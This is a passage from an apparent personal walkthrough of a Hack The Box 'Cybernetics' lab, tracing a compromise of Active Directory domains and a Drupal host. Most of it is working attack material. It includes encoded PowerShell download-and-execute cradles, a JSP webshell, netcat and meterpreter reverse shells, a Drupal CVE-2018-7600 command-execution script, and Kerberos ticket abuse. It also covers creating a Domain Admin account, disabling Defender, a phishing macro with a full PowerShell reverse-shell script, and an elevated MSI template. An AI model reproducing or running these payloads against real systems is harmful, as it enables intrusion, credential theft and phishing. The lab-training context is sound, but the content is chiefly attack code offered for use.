This will produce something like:


 1    SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
      HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
      AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA=




Which can be embedded into the         jsp   payload:


 1    <%@ page import="java.io.*" %>
 2    <%
 3         try {
 4             Process p =
      Runtime.getRuntime().exec("C:\\Windows\\System32\\WindowsPowerShell\\V1.0\\po
      wershell.exe -nop -encodedcommand
      SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
      HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
      AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA=");
 5         }
 6         catch(IOException e) {
 7             e.printStackTrace();
 8         }
 9    %>




Upload:

## Page 50

1   Invoke-WebRequest -Uri 'http://10.10.14.9:443/mez0.jsp' -OutFile
     'c:\\ActiveMQ\\webapps\\admin\\mez0.jsp'




And its up:


 1   -a----        4/22/2020   6:11 AM           1357 mez0.jsp




Exfiltrating ActiveMQ

First, get a Cobalt Strike Beacon:



 1   powershell.exe -nop -encodedcommand
     SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
     HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
     AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA=




On Kali:


 1   /pentest/inf/chisel/chisel_1.4.0_linux_amd64 server -p 80 --reverse




On m3webaw, get a shell from Cobalt Strike :


 1   shell .\nc64.exe 10.10.14.9 80 -e
     "C:\\Windows\\System32\\WindowsPowerShell\\V1.0\\powershell.exe"




And upload chisel , then:


 1   .\chisel_1.4.0_windows_amd64.exe client 10.10.14.9:80 R:8161:127.0.0.1:8161




Now its connected:

## Page 51

1   2020/04/22 06:28:07 client: Connecting to ws://10.10.14.9:80
 2   2020/04/22 06:28:07 client: Fingerprint
     2b:ef:58:48:18:4c:b7:1c:2b:4b:ad:17:68:6d:20:7b
 3   2020/04/22 06:28:07 client: Connected (Latency 19.9761ms)




I can now browse to ActiveMQ on http://127.0.0.1:8161/ with:


 1   admin:3f18DV^t!svBV4ntcrLRTWi2XaMCDK




By browsing to http://127.0.0.1:8161/admin/mez0.jsp and triggered a beacon.
From there, I got a proper netcat shell:


 1   shell .\nc64.exe 10.10.14.9 80 -e
     "C:\\Windows\\System32\\WindowsPowerShell\\V1.0\\powershell.exe"




As this user had no path, I fixed it by doing this:


 1   $Env:Path +=
     "C:\Windows\system32;C:\Windows;C:\Windows\System32\Wbem;C:\Windows\System32\
     WindowsPowerShell\v1.0;C:\Program Files\dotnet;C:\Program Files\Microsoft
     Windows Performance Toolkit;C:\Program Files\Microsoft SQL
     Server\130\Tools\Binn;C:\Program Files\Microsoft SQL Server\Client
     SDK\ODBC\170\Tools\Binn;C:\Users\svc_apache\AppData\Local\Microsoft\WindowsAp
     ps;"

## Page 52

Now, I can do this:


 1       PS C:\users\svc_apache> whoami
 2       whoami
 3       m3c\svc_apache
 4       PS C:\users\svc_apache> hostname
 5       hostname
 6       m3webaw




GenericWrite over M3DC

As seen here:




This is the abuse info :



     “
     The user SVC_APACHE@M3C.LOCAL has generic write access to the
     computer M3DC.M3C.LOCAL. Generic Write access grants you the ability to
     write to any non-protected attribute on the target object, including "members"
     for a group, and "serviceprincipalnames" for a user




First, get PowerView and PowerMad on the host. As PowerView got caught by AV,
I had to switch to SharpView :

## Page 53

1    PS C:\users\svc_apache> .\SharpView.exe
 2    .\SharpView.exe
 3    Ex: SharpView.exe Method-Name -Switch -String domain -Array domain,user -Enum
      ResetPassword -IntEnum CREATED_BY_SYSTEM,APP_BASIC -PointEnum
      ResetPassword,All -Credential admin@domain.local/password
 4    Execute 'Sharpview.exe <Method-Name> -Help' to get arguments list and
      expected types




Testing this:


 1    .\SharpView.exe Get-DomainController -Domain m3c.local




Returned:


  1   Forest                           : m3c.local
  2   CurrentTime                      : 4/30/2020 10:02:27 AM
  3   HighestCommittedUsn              : 204976
  4   OSVersion                        : Windows Server 2016 Standard
  5   Roles                            : {SchemaRole, NamingRole, PdcRole, RidRole,
      InfrastructureRole}
  6   Domain                           : m3c.local
  7   IPAddress                        : 10.9.20.10
  8   SiteName                         : Default-First-Site-Name
  9   InboundConnections               : {}
 10   OutboundConnections              : {}
 11   Name                             : m3dc.m3c.local
 12   Partitions                       : {DC=m3c,DC=local,
      CN=Configuration,DC=m3c,DC=local,
      CN=Schema,CN=Configuration,DC=m3c,DC=local,
      DC=DomainDnsZones,DC=m3c,DC=local, DC=ForestDnsZones,DC=m3c,DC=local}




The Attack


The easiest way to do this is to impersonate an admin, in this case:
 Norma.Branham .


First, get a ticket for svc_apache :


 1    .\Rubeus.exe tgtdeleg




And then add it to the klist:

## Page 54

1   .\Rubeus.exe s4u /user:svc_apache
     /ticket:doIFFDCCBRCgAwIBBaEDAgEWooIEIDCCBBxhggQYMIIEFKADAgEFoQsbCU0zQy5MT0NBT
     KIeMBygAwIBAqEVMBMbBmtyYnRndBsJTTNDLkxPQ0FMo4ID3jCCA9qgAwIBEqEDAgECooIDzASCA8
     jYINRUv9Q0VUkrMZ7AkfQwYkCToiazmfRkPcCnfbVleOoSQg3R0xUI0LhCfD2seLCb8QhuZ4K+ckO
     8mAF4CyJJQHZd4yiW0UsDKb6JnsOhWjKZM4Kl3rL0QRuKPXD1HYPVC8naoI57izH9ZIi+ApAdQTSU
     UNjSiVdgwy482kbQBBcIyNMp4QOQm1eMBfcYk57UF9zZE7O3MJYTK8qP427Qa8Rcc0Jy9hCFAxs+A
     qHOb+aHuhe5c7awOOlLgctnf4t40a21FblZOruClUHs9amxbwMV3xw7ShhOsYw8yDtNKylHnOmQSx
     9CU24ckey/7Hw8qfWEeZa8O6dNz2BtpctLrKPf79NM2fIbkHJ0MsG5vXp3EZb5MKXySYZfchz88oM
     g8AWeAh2WeuoK2GJCL9GERyGjmwzK5eK08hFNYmUQlzO9wSNu+E71Yp/9By/4QEOqAt8YuckmNxNF
     LKJafYGXBnc3aKBMGgU0H7wsKT03xB54vFvNDX7nH/Sq7uDPe3cKWE0VP7lMu1ZOdJ4ytipc0ITpi
     BOo5f/wPuQ3c1nXYvCMw0uKn0ep4eip/YDuyYUsn7NzrmijI85+wJNi6dEau6pW8m2AX8bgD81g/8
     VoB2g9i7qao6sLpwq623Bci7LKdOg00x/1ifNFVgsB8zY1DcIP1k+YEurCgHEBC7lp7RQIaqLGctr
     PERbGTbTqime+bxTqegvchLFIjKwI4Q+aKtgrwV/qJnzMLPCutjxUCbe62sml92+3WZVkmG2zOM+O
     u4pCMYUSQQ0NWzehc8El4+1G8B6Y9TF8dR4pzWpLdUX4h9V4QjCgSPC2zRpAQyI1ToL1p6chhnFZT
     2/W09Y5GBhllujWkbdAMwfRaXTnuIDH8A8LcdAWmMPb/6u9V5AWsB01xyV+XwZgb/817eM5ZYpMuc
     sY+c+6D4Ue0zjhrBZYNAHVJWdXXBafXK9pPwtzUrsPdwhKpTkL4imsgthMMGE49j6ZkHxYB7m0VC3
     cx7c8P0koKQCfkMDhzLtBA81+pOxa62YSFJVS/krHCkE9KY4T5/SHZCpURnUnp4pU7vRhExn9kiSN
     uI9WJ09PlW2z9nvwDYBBlzjzlsqwYnX5eTomIXe2R6Ysi0Mf/lHjE1d2bo1SI34HJIhgSgiBLkLCK
     JvIFjz5hfZ05bhQ7I2IP4wRxveOMXsfIWumk3dhBwLVIU6EJfBvSuHWNftZNYhTqfNNPP0+YhRRvc
     RUyCzrbbOha+duq2beIVviIBB9yiG8cnMGZm1Smx2h7YJhDTrKPd/AFihxMaOB3zCB3KADAgEAooH
     UBIHRfYHOMIHLoIHIMIHFMIHCoCswKaADAgESoSIEILe2A7eahUkcUxambg8bW+iM86Jh4KzBrHFl
     yesu9XZ1oQsbCU0zQy5MT0NBTKIXMBWgAwIBAaEOMAwbCnN2Y19hcGFjaGWjBwMFAGChAAClERgPM
     jAyMDA1MDIxNDA5NDZaphEYDzIwMjAwNTAzMDAwMDE4WqcRGA8yMDIwMDUwOTE0MDAxOFqoCxsJTT
     NDLkxPQ0FMqR4wHKADAgECoRUwExsGa3JidGd0GwlNM0MuTE9DQUw=
     /impersonateuser:Norma.Branham /domain:m3c.local /msdsspn:cifs/m3dc
     /dc:m3dc.m3c.local /ptt




Then test access with:


 1   dir \\m3dc\c$




This should output:


 1   PS C:\users\svc_sql> dir \\m3dc\c$
 2       Directory: \\m3dc\c$
 3   ----                 -------------        ------ ----
 4   d-----        11/19/2019    9:58 PM              PerfLogs
 5   d-r---          1/23/2020   11:53 PM             Program Files
 6   d-----           1/2/2020   10:39 AM             Program Files (x86)
 7   d-----           5/2/2020   11:01 AM             temp
 8   d-r---           1/6/2020   12:15 PM             Users
 9   d-----           5/2/2020   11:03 AM             Windows




Finally, get a session:

## Page 55

1   .\PsExec64.exe \\m3dc cmd /c "powershell.exe -nop -encodedcommand
     SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
     HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
     AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA="




With that, dump creds in Cobalt Strike . Now its possible to get easy access.



                      Persistent Control of M3.LOCAL

The quickest way to get here is to execute the foothold-cobalt.py script which
will spawn a beacon. Then, jump to m3sqlw and get a beacon:


 1   shell osql -E -S "CYWEBDW" -Q "EXECUTE('sp_configure
     ''xp_cmdshell'',1;RECONFIGURE;') AT [m3sqlw.m3c.local]"
 2   shell osql -S CYWEBDW\SQLEXPRESS -E -Q "EXECUTE('master..xp_cmdshell
     ''powershell.exe -nop -encodedcommand
     SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
     HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
     AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA=''') AT
     [m3sqlw.m3c.local]"




Next, generate the ticket:


 1   cd c:\users\svc_sql
 2   shell .\Rubeus.exe asktgt /user:administrator
     /aes256:557c01a3306b1a21f5b1f4efb36daa24c1757398899dcd8a06f106ba169103f5 /ptt




And then upload PSExec64.exe and execute it to get a new beacon:


 1   shell .\PsExec64.exe -accepteula \\m3dc cmd /c "powershell.exe -nop -
     encodedcommand
     SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
     HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
     AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA="




                      Starting the Enumeration again

With the beacon, I can now trigger add a Domain Administrator:

## Page 56

1      shell net users mez0 mez0mez0123! /add /domain & net group "Domain Admins"
        mez0 /add




And then get a new session as that user:


 1      shell .\PsExec64.exe -accepteula -u m3c\mez0 -p mez0mez0123! \\m3dc cmd /c
        "powershell.exe -nop -encodedcommand
        SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBuA
        HQAKQAuAGQAbwB3AG4AbABvAGEAZABzAHQAcgBpAG4AZwAoACcAaAB0AHQAcAA6AC8ALwAxADAALg
        AxADAALgAxADQALgAxADAAOgA0ADQAMwAvAGEAbQBzAGkALgBwAHMAMQAnACkAKQA="




Flag:


 1      Cyb3rN3t1C5{C0n$tr@!n3d!}




With that, I want to work out of a shell rather than Cobalt Strike . So, upload
nc64.exe     and:



 1      shell .\nc64.exe 10.10.14.9 80 -e
        "C:\\Windows\\System32\\WindowsPowerShell\\V1.0\\powershell.exe"




Kill defender:


 1      Set-MpPreference -DisableRealtimeMonitoring $true




 Forest Enumeration


Using PowerView I found a new Forest:


 1      Get-DomainTrust




Which found:

## Page 57

1       SourceName       : m3c.local
 2       TargetName       : cyber.local
 3       TrustType        : WINDOWS_ACTIVE_DIRECTORY
 4       TrustAttributes : FOREST_TRANSITIVE
 5       TrustDirection   : Outbound
 6       WhenCreated      : 1/5/2020 4:27:58 PM
 7       WhenChanged      : 3/6/2020 1:34:11 PM




     “
     FOREST_TRANSITIVE (0x00000008) – cross-forest trust between the root
     of two domain forests running at least domain functional level 2003 or
     above.




Quote from @Thalpius:



     “
     This was something that messed with my head when I started—from an
     offensive perspective, what we care about is the direction of access, not the
     direction of the trust. With a one-way trust where A -trusts-> B, if the trust is
     enumerated from A, the trust is marked as outbound, while if the same trust
     is enumerated from B the trust is marked as inbound, while the potential
     access is from B to A.




In this case, m3c.local is the perspective of which the enumeration is done. So,
the trust direction is outbound meaning that cyber.local trusts m3c.local . If this
enumeration was done from cyber.local , then TrustDirection would be
inbound . I think .


Really, this is the bible: http://www.harmj0y.net/blog/redteaming/a-guide-to-attackin
g-domain-trusts/

Here is another domain:


 1       TopLevelNames            : {cyber.local}
 2       ExcludedTopLevelNames    : {}
 3       TrustedDomainInformation : {cyber.local, core.cyber.local}
 4       SourceName               : m3c.local
 5       TargetName               : cyber.local
 6       TrustType                : Forest
 7       TrustDirection           : Outbound

## Page 58

The top level is cyber.local , but it also has core.cyber.local as a trusted
domain.

Looking in DNS Manager :




The IPs:


 1   core.cyber.local: 10.9.15.10
 2   cyber.local: 10.9.10.10




Scanning for new hosts

Using these as /24s I used the following to find hosts:


 1   1..254 | % {"10.9.15.$($_): $(Test-Connection -count 1 -comp 10.9.15.$($_) -
     quiet)"}
 2   1..254 | % {"10.9.10.$($_): $(Test-Connection -count 1 -comp 10.9.10.$($_) -
     quiet)"}




This resulted in:


 1   10.9.15.1: True
 2   10.9.15.10: True
 3   10.9.15.11: True
 4   10.9.15.12: True
 5   10.9.15.200: True
 6   10.9.15.201: True




Ports:


 1   10.9.15.11:80




 Drupal Enumeration


To assess this, I opened a SOCKS Server on tcp/13004 as SYSTEM on the
Domain Controller and tested with curl :

## Page 59

1      HTTP/1.1 200 OK
  2      Date: Wed, 06 May 2020 09:23:12 GMT
  3      Server: Apache/2.4.29 (Ubuntu)
  4      Cache-Control: must-revalidate, no-cache, private
  5      X-Drupal-Dynamic-Cache: MISS
  6      X-UA-Compatible: IE=edge
  7      Content-language: en
  8      X-Content-Type-Options: nosniff
  9      X-Frame-Options: SAMEORIGIN
 10      Expires: Sun, 19 Nov 1978 05:00:00 GMT
 11      X-Generator: Drupal 8 (https://www.drupal.org)
 12      X-Drupal-Cache: HIT
 13      Content-Type: text/html; charset=UTF-8




The host appears to be Drupal . For a quick scan, I threw droopescan at it to get
the version:


 1       proxychains droopescan scan drupal -u http://10.9.15.11 --enumerate v




This found the version to be 8.4.5 :


 1       [+] Possible version(s):


 2           8.4.5
 3
 4       [+] Scan finished (0:00:01.666233 elapsed)




To browse to the host:


 1       chromium --proxy-server="socks4://127.0.0.1:13004"




Looking through the website, it reveals an email address:



     “
     In an effort to increase our security posture, we have moved forward with
     user certificate authentication. If you haven't had the opportunity to come into
     the office or are using your own devices, you can request a certificate via the
     certenroll API (see below). For more information on this process check out h
     ttps://blogs.technet.microsoft.com/askds/2010/05/25/enabling-cep-and-ces-for

## Page 60

-enrolling-non-domain-joined-computers-for-certificates/ . If you're still having
  issues email Ilene_Rasch@cyber.local over at Help Desk. Furthermore, we
  have started to roll out our network segmentation plan to only allow business
  related traffic. We also deployed Zabbix with an API to increase our
  systems/network visibility. The process is simple, the zabapi user logs in,
  collects information and sends it back to the console. Requesting a user
  certificate can only be done from a windows machine

      1. Request a certificate from https://certenroll.cyber.local/ADPolicyProvider_
        CEP_UsernamePassword/service.svc/CEP (Public IP: 10.10.110.11.
        Requires RootCA from the parent SYSVOL directory)
      2. Once you have a certificate you can authenticate to Email and Jenkins
        User Email: https://mail.cyber.local/owa (Public IP: 10.10.110.12) Jenkins:
        https://jenkins.cyber.local (Public IP: 10.10.110.12. Only DevOPS can
        authenticate to this portal) Have a wonderful day



Googling the version, I found this: https://github.com/a2u/CVE-2018-7600/blob/ma
ster/exploit.py

I reworked the code into a pseudo-shell:


  1     #!/usr/bin/env python3
  2     import requests
  3
  4     print ('CVE-2018-7600: Mez0')
  5
  6     target = 'http://10.9.15.11/'
  7     url = target + 'user/register?
        element_parents=account/mail/%23value&ajax_form=1&_wrapper_format=drupal_aja
        x'
  8
  9     proxies = {'http': 'socks4://127.0.0.1:13004', 'https':
        'socks4://127.0.0.1:13004'}
 10     verify = False
 11
 12     while True:
 13          cmd = input('> ')
 14          payload = f'bash -c {cmd} | tee payload.txt'
 15          data = {'form_id': 'user_register_form', '_drupal_ajax': '1',
        'mail[#post_render][]': 'exec', 'mail[#type]': 'markup', 'mail[#markup]':
        payload}
 16          r = requests.post(url, proxies=proxies, data=data, verify=verify)
 17          check = requests.get(target + 'payload.txt', proxies=proxies,
        verify=verify)
 18          if check.status_code != 200:
 19              sys.exit("Not exploitable")

## Page 61

20       else:
 21             print(check.text)




Running this gives me code execution:


  1   {20-05-06 12:13}kali:~/Dropbox/htb/pro-labs/cybernetics/logs/scripts root#
      ./drupal.py
  2   CVE-2018-7600: Mez0
  3   > ls -l
  4   LICENSE.txt
  5   README.txt
  6   autoload.php
  7   composer.json
  8   composer.lock
  9   core
 10   example.gitignore
 11   hello.txt
 12   index.php
 13   modules
 14   payload.txt
 15   profiles
 16   robots.txt
 17   sites
 18   themes
 19   update.php
 20   vendor
 21   web.config
 22
 23   > whoami
 24   www-data
 25
 26   > hostname
 27   corewebdl




 corewebdl


This host is on the new subnet:

## Page 62

1    eth0: flags=4163<UP,BROADCAST,RUNNING,MULTICAST>      mtu 1500
 2       inet 10.9.15.11    netmask 255.255.255.0   broadcast 10.9.15.255
 3       inet6 fe80::250:56ff:feb9:3ba7     prefixlen 64    scopeid 0x20<link>
 4       ether 00:50:56:b9:3b:a7     txqueuelen 1000    (Ethernet)
 5       RX packets 53074      bytes 6999347 (6.9 MB)
 6       RX errors 0   dropped 45    overruns 0   frame 0
 7       TX packets 63503      bytes 68162032 (68.1 MB)
 8       TX errors 0   dropped 0 overruns 0    carrier 0    collisions 0




Its a Ubuntu host:


 1    Distributor ID: Ubuntu
 2    Description:     Ubuntu 18.04.3 LTS
 3    Release:         18.04
 4    Codename:        bionic




In /var/www/ , I found a flag:


 1    Cyb3rN3t1C5{W3lC0m3_2_Cyb3rn3t!cs}




I can ping the domain controller, but not myself:


  1   > ping -c 2 10.9.20.10
  2   Payload: rm payload.txt; bash -c 'ping -c 2 10.9.20.10' | tee payload.txt
  3   PING 10.9.20.10 (10.9.20.10) 56(84) bytes of data.
  4   64 bytes from 10.9.20.10: icmp_seq=1 ttl=127 time=0.385 ms
  5   64 bytes from 10.9.20.10: icmp_seq=2 ttl=127 time=0.645 ms
  6
  7   --- 10.9.20.10 ping statistics ---
  8   2 packets transmitted, 2 received, 0% packet loss, time 1029ms
  9   rtt min/avg/max/mdev = 0.385/0.515/0.645/0.130 ms
 10
 11   > ping -c 2 10.10.14.9
 12   Payload: rm payload.txt; bash -c 'ping -c 2 10.10.14.9' | tee payload.txt
 13   PING 10.10.14.9 (10.10.14.9) 56(84) bytes of data.
 14
 15   --- 10.10.14.9 ping statistics ---
 16   2 packets transmitted, 0 received, 100% packet loss, time 1010ms




To get a more consistent shell, I did the following:

## Page 63

1   msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=10.10.14.9 LPORT=80 -f
     elf -o revtcp.elf




And then from the RCE :



 1   echo
     "f0VMRgIBAQAAAAAAAAAAAAIAPgABAAAAeABAAAAAAABAAAAAAAAAAAAAAAAAAAAAAAAAAEAAOAAB
     AAAAAAAAAAEAAAAHAAAAAAAAAAAAAAAAAEAAAAAAAAAAQAAAAAAA+gAAAAAAAAB8AQAAAAAAAAAQA
     AAAAAAASDH/aglYmbYQSInWTTHJaiJBWrIHDwVIhcB4UWoKQVlQailYmWoCX2oBXg8FSIXAeDtIl0
     i5AgAAUAoKDgdRSInmahBaaipYDwVZSIXAeSVJ/8l0GFdqI1hqAGoFSInnSDH2DwVZWV9IhcB5x2o
     8WGoBXw8FXmp+Wg8FSIXAeO3/5g==" |base64 -d > revtcp.elf




And when in:


 1   python -c 'import pty; pty.spawn("/bin/bash")'




As per the requirement to grab the crt file, it was identified:



 1   www-data@corewebdl:~/html/drupal$ smbclient //10.9.10.10/SYSVOL -U
     'CORE\george.wirth'%'v765#QLm^8' -c 'recurse;ls'|grep crt -B5
 2   WARNING: The "syslog" option is deprecated
 3
 4   \cyber.local\scripts
 5     .                                   D          0   Sun Jan 12 09:26:20 2020
 6     ..                                  D          0   Sun Jan 12 09:26:20 2020
 7     ADFS-Token.cer                      A       736    Tue Dec 31 02:19:46 2019
 8     cydc.cyber.local_Cyber-CA.crt       A       468    Tue Dec 31 01:51:08 2019
 9   www-data@corewebdl:~/html/drupal$




Downloading it:


 1   smbclient //10.9.10.10/SYSVOL/ -U 'CORE\george.wirth'%'v765#QLm^8'




 1   {20-05-12 19:21}kali:~/Dropbox/htb/pro-labs/cybernetics/loot/certs root# ll
 2   total 8.0K
 3   -rw-r--r-- 1 root root 736 May 12 19:20 ADFS-Token.cer
 4   -rw-r--r-- 1 root root 468 May 12 19:20 cydc.cyber.local_Cyber-CA.crt

## Page 64

“Note: I was given these creds:          george.wirth'%'v765#QLm^8   but apparently
  theyre in descriptions.




 Gaining Access to mail.cyber.local


Adding to hosts :


  1   # Copyright (c) 1993-2009 Microsoft Corp.
  2   #
  3   # This is a sample HOSTS file used by Microsoft TCP/IP for Windows.
  4   #
  5   # This file contains the mappings of IP addresses to host names. Each
  6   # entry should be kept on an individual line. The IP address should
  7   # be placed in the first column followed by the corresponding host name.
  8   # The IP address and the host name should be separated by at least one
  9   # space.
 10   #
 11   # Additionally, comments (such as these) may be inserted on individual
 12   # lines or following the machine name denoted by a '#' symbol.
 13   #
 14   # For example:
 15   #
 16   #         102.54.94.97       rhino.acme.com            # source server
 17   #         38.25.63.10        x.acme.com                # x client host
 18   10.10.110.11      certenroll.cyber.local
 19   10.10.110.12      mail.cyber.local
 20   10.10.110.12      adfs.cyber.local
 21   # localhost name resolution is handled within DNS itself.
 22   #   127.0.0.1            localhost
 23   #   ::1                  localhost




Open certmgr under Current User :

## Page 65

Then:

Import cydc.cyber.local_Cyber-CA.crt and ADFS-Token.cer into Trusted Root
Certificate Authorities .


Then:


 1   Personal > Right Click > All Tasks > Advanced Operations > Manage Enrollement
     Policies




When the new window appears, click Add... . Then, in the Enter enrollment
Policy server URI   input, add:

https://certenroll.cyber.local/ADPolicyProvider_CEP_UsernamePassword/service.s
vc/CEP

Change the authentication type to Username/password and click Validate
Server . When this prompts, use these credentials:




 1   core\george.wirth
 2   v765#QLm^8




If this works, then the dialogue box at the bottom should read:

## Page 66

1   The URI
     "https://certenroll.cyber.local/ADPolicyProvider_CEP_UsernamePassword/service
     .svc/CEP" was validated successfully.
 2
 3   Enrollment ID
 4        {03139639-C42D-4385-BE39-A32EABC28047}
 5   Enrollment Friendly Name
 6        Cyber-ADCS




Now, from the same place:


 1   Personal > Right Click > All Tasks > Advanced Operations > Manage Enrollement
     Policies




Request a new Certificate. If all is going well, then the Cyber-ADCS cert should
already be populated:




After hitting Next , Check UserCert and hit Enroll . This will respond with an
error, click continue for a prompt and use:


 1   core\george.wirth
 2   v765#QLm^8

## Page 67

The happy sign:




For the access error, Im going to guess it tried to use Windows Integration and
failed because I'm not authenticated to the host as a domain user.

And then browse to: https://mail.cyber.local/owa/



 Emailing Ilene


The next step is to gain access to ilene.rasch@cyber.local .

This macro will be used for the payload and this line is where the payload will go
within the macro.

On a bad payload:




The line I'm adding:

## Page 68

1    cmdStr = "powershell.exe -noexit -ep bypass -c IEX((New-Object
      System.Net.WebClient).DownloadString('http://10.10.14.10:80/shell.ps1'))   #"




Where shell.ps1 is:



 1    $socket = new-object System.Net.Sockets.TcpClient('10.10.14.10', 443);
 2    if($socket -eq $null){exit 1}
 3    $stream = $socket.GetStream();
 4    $writer = new-object System.IO.StreamWriter($stream);
 5    $buffer = new-object System.Byte[] 1024;
 6    $encoding = new-object System.Text.AsciiEncoding;
 7    do
 8    {
 9         $writer.Flush();
 10        $read = $null;
 11        $res = ""
 12        while($stream.DataAvailable -or $read -eq $null) {
 13            $read = $stream.Read($buffer, 0, 1024)
 14        }
 15        $out = $encoding.GetString($buffer, 0,
      $read).Replace("`r`n","").Replace("`n","");
 16        if(!$out.equals("exit")){
 17            $args = "";
 18            if($out.IndexOf(' ') -gt -1){
 19                $args = $out.substring($out.IndexOf(' ')+1);
 20                $out = $out.substring(0,$out.IndexOf(' '));
 21                if($args.split(' ').length -gt 1){
 22                    $pinfo = New-Object System.Diagnostics.ProcessStartInfo
 23                    $pinfo.FileName = "cmd.exe"
 24                    $pinfo.RedirectStandardError = $true
 25                    $pinfo.RedirectStandardOutput = $true
 26                    $pinfo.UseShellExecute = $false
 27                    $pinfo.Arguments = "/c $out $args"
 28                    $p = New-Object System.Diagnostics.Process
 29                    $p.StartInfo = $pinfo
 30                    $p.Start() | Out-Null
 31                    $p.WaitForExit()
 32                    $stdout = $p.StandardOutput.ReadToEnd()
 33                    $stderr = $p.StandardError.ReadToEnd()
 34                    if ($p.ExitCode -ne 0) {
 35                           $res = $stderr
 36                    } else {
 37                           $res = $stdout
 38                    }
 39                }
 40                else{
 41                    $res = (&"$out" "$args") | out-string;
 42                }
 43            }

## Page 69

44             else{
 45                 $res = (&"$out") | out-string;
 46             }
 47             if($res -ne $null){
 48             $writer.WriteLine($res)
 49         }
 50         }
 51   }While (!$out.equals("exit"))
 52   $writer.close();
 53   $socket.close();
 54   $stream.Dispose()




After installing Python, run this:


 1    python.exe -m http.server 80




Make sure the script is in the directory and save the macro out as docm .

It works!




 Escalating


  1   [*] Running Invoke-AllChecks
  2   [*] Checking if user is in a local group with administrative privileges...
  3   [*] Checking for unquoted service paths...
  4   [*] Checking service executable and argument permissions...
  5   [*] Checking service permissions...
  6   [*] Checking %PATH% for potentially hijackable DLL locations...
  7   ModifiablePath      : C:\Users\Ilene.Rasch\AppData\Local\Microsoft\WindowsApps
  8   IdentityReference : core\Ilene.Rasch
  9   Permissions         : {WriteOwner, Delete, WriteAttributes, Synchronize...}
 10   %PATH%              : C:\Users\Ilene.Rasch\AppData\Local\Microsoft\WindowsApps
 11   AbuseFunction       : Write-HijackDll -DllPath
 12
      'C:\Users\Ilene.Rasch\AppData\Local\Microsoft\WindowsApps\wlbsctrl.dll'
 13   [*] Checking for AlwaysInstallElevated registry key...
 14   AbuseFunction : Write-UserAddMSI
 15   [*] Checking for Autologon credentials in registry...
 16   DefaultDomainName      : core.cyber.local
 17   DefaultUserName        : Ilene.Rasch
 18   DefaultPassword        :
 19   AltDefaultDomainName :
 20   AltDefaultUserName     :

## Page 70

21   AltDefaultPassword      :
 22   [*] Checking for modifidable registry autoruns and configs...
 23   [*] Checking for modifiable schtask files/configs...
 24   [*] Checking for unattended install files...
 25   [*] Checking for encrypted web.config strings...
 26   [*] Checking for encrypted application pool and virtual directory
      passwords...
 27   [*] Checking for plaintext passwords in McAfee SiteList.xml files....
 28   [*] Checking for cached Group Policy Preferences .xml files....




Presumably, its Write-UserAddMSI .



  “
  AlwaysInstallElevated is functionality that offers all users(especially the low
  privileged user) on a windows machine to run any MSI file with elevated
  privileges. MSI is a Microsoft based installer package file format which is
  used for installing, storing and removing of a program.




The above is taken from: https://hacknpentest.com/windows-privilege-escalation-vi
a-alwaysinstallelevated-technique/

first, download wix and then use this as a template to create the following out to
 something.wix :




  1   <?xml version="1.0"?>
  2   <Wix xmlns="http://schemas.microsoft.com/wix/2006/wi">
  3      <Product
  4         Id="*"
  5         UpgradeCode="12345678-1234-1234-1234-111111111111"
  6         Name="Example Product Name"
  7         Version="0.0.1"
  8         Manufacturer="Example Company Name"
  9         Language="1033">
 10
 11         <Package InstallerVersion="200" Compressed="yes" Comments="Windows
      Installer Package" InstallPrivileges="elevated"/>
 12         <Media Id="1" Cabinet="product.cab" EmbedCab="yes"/>
 13
 14
 15         <Directory Id="TARGETDIR" Name="SourceDir">
 16            <Component Id="ApplicationFiles" Guid="12345678-1234-1234-1234-
      222222222222"/>
 17         </Directory>
 18
 19         <Feature Id="DefaultFeature" Level="1">

## Page 71

20                 <ComponentRef Id="ApplicationFiles"/>
 21            </Feature>
 22
 23   <!-- Execute SYSTEM shell back either via executable or powershell one-liner
      -->
 24   <!-- ExeCommand         ='powershell -nop -w hidden -enc
      SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAG4AZQB0AC4AdwBlAGIAYwBsAGkAZQBu
